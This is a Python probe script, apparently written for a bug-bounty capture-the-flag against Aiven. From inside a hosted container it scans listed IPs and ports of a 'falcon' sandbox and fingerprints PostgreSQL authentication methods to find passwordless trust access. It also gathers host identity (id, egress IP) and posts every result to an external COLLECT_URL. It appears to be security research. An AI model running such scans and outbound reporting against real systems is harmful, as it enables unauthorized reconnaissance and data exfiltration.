#!/usr/bin/env python3
"""
Peer-discovery leverage probe: test the IPs and ports other researchers published,
FROM INSIDE AIVEN'S NETWORK.

Their hypothesis (reyyanxahmed/aiven-ctf-probe, xzakar/ctf-egress-probe):
  the falcon sandbox exposes an INTERNAL, trust-authenticated postgres port,
  reachable "from this cloud".

They tested from a normal host. This runs from an Aiven Runtime application
container, which is the vantage they were reaching for.

For each candidate target we record, as DATA ONLY:
  - TCP reachability and connect latency
  - whether the server speaks the postgres protocol at all
  - the AUTH REQUEST CODE it sends (0=OK/trust, 5=MD5, 10=SASL, 3=cleartext,
    7=GSS, and the pg_hba rejection signatures)
  - the first bytes of any banner

No credentials are used. A trust (code 0) answer would be the CTF primitive;
we record the fact, not an exploitation step.

Reports to COLLECT_URL. Read-only w.r.t. the target.
"""
import json
import os
import socket
import struct
import subprocess
import threading
import time
import urllib.request

COLLECT = os.environ.get("COLLECT_URL", "")
RESULTS = []

# peer-published candidates + the currently-live sandbox + our own services for control
PEER_IPS = ["129.80.194.150", "132.145.191.135", "132.145.163.127"]
LIVE = "150.136.145.120"
LIVE_NAME = "falcon-bug-bounty-flag-pgsql-dev-sandbox.e.aivencloud.com"
PORTS = [12691, 12692, 5432, 5433, 22293, 54321, 28001, 15049]


def report(payload):
    RESULTS.append(payload)
    if COLLECT:
        try:
            urllib.request.urlopen(urllib.request.Request(
                COLLECT, data=json.dumps(payload).encode(),
                headers={"Content-Type": "application/json"}, method="POST"), timeout=15)
        except Exception as exc:  # noqa: BLE001
            print("report failed:", exc, flush=True)
    print(json.dumps(payload)[:400], flush=True)


def sh(cmd):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, timeout=20, text=True)
        return (p.stdout or "") + (p.stderr or "")
    except Exception as exc:  # noqa: BLE001
        return "ERR " + str(exc)


def tcp(host, port, timeout=5.0):
    t0 = time.time()
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        dt = int((time.time() - t0) * 1000)
        return s, dt
    except Exception:  # noqa: BLE001
        return None, None


def pg_auth_probe(sock, user="postgres", db="postgres"):
    """Send a startup packet and read what the server asks for. Data only."""
    try:
        params = b"user\x00" + user.encode() + b"\x00database\x00" + db.encode() + b"\x00\x00"
        body = struct.pack("!i", 196608) + params
        sock.sendall(struct.pack("!i", len(body) + 4) + body)
        sock.settimeout(8)
        data = sock.recv(4096)
        if not data:
            return {"reply": "empty"}
        tag = data[0:1]
        if tag == b"R":
            code = struct.unpack("!i", data[5:9])[0]
            names = {0: "AUTH_OK(trust!)", 2: "KERBEROS", 3: "CLEARTEXT", 5: "MD5",
                     7: "GSS", 9: "SSPI", 10: "SASL", 11: "SASL_CONT", 12: "SASL_FINAL"}
            extra = ""
            if code == 10:
                extra = data[9:9 + 64].split(b"\x00")[0].decode("latin1", "replace")
            return {"reply": "AuthenticationRequest", "code": code,
                    "method": names.get(code, "code%d" % code), "sasl": extra,
                    "raw": data[:40].hex()}
        if tag == b"E":
            parts = data[1:].split(b"\x00")
            return {"reply": "ErrorResponse", "severity": parts[0].decode("latin1", "replace"),
                    "code": parts[1].decode("latin1", "replace") if len(parts) > 1 else "",
                    "message": parts[2].decode("latin1", "replace") if len(parts) > 2 else "",
                    "raw": data[:120].hex()}
        return {"reply": "other", "first": tag.decode("latin1", "replace"), "raw": data[:60].hex()}
    except Exception as exc:  # noqa: BLE001
        return {"reply": "exc", "error": type(exc).__name__}


def run():
    time.sleep(2)
    report({"phase": "identity", "host": socket.gethostname(), "id": sh("id").strip()[:80],
            "egress": sh("curl -s -m 8 https://ifconfig.me/").strip()[:40]})

    report({"phase": "dns",
            "live_name": sh("getent hosts %s" % LIVE_NAME).strip()[:120],
            "peer_ips": {ip: sh("getent hosts %s" % ip).strip()[:80] for ip in PEER_IPS}})

    for ip in PEER_IPS + [LIVE]:
        for port in PORTS:
            sock, ms = tcp(ip, port)
            if sock is None:
                continue
            rep = pg_auth_probe(sock)
            try:
                sock.close()
            except Exception:  # noqa: BLE001
                pass
            report({"phase": "target", "ip": ip, "port": port, "connect_ms": ms,
                    "pg": rep})
            time.sleep(0.5)

    report({"phase": "done", "count": len(RESULTS)})


def serve():
    port = int(os.environ.get("PORT", "8080"))
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", port))
    srv.listen(16)
    while True:
        try:
            c, _ = srv.accept()
            c.recv(4096)
            body = json.dumps({"service": "zzpeerprobe", "results": RESULTS}).encode()
            c.sendall(b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: "
                      + str(len(body)).encode() + b"\r\n\r\n" + body)
            c.close()
        except Exception:  # noqa: BLE001
            pass


if __name__ == "__main__":
    threading.Thread(target=run, daemon=True).start()
    print("zzpeerprobe listening", flush=True)
    serve()
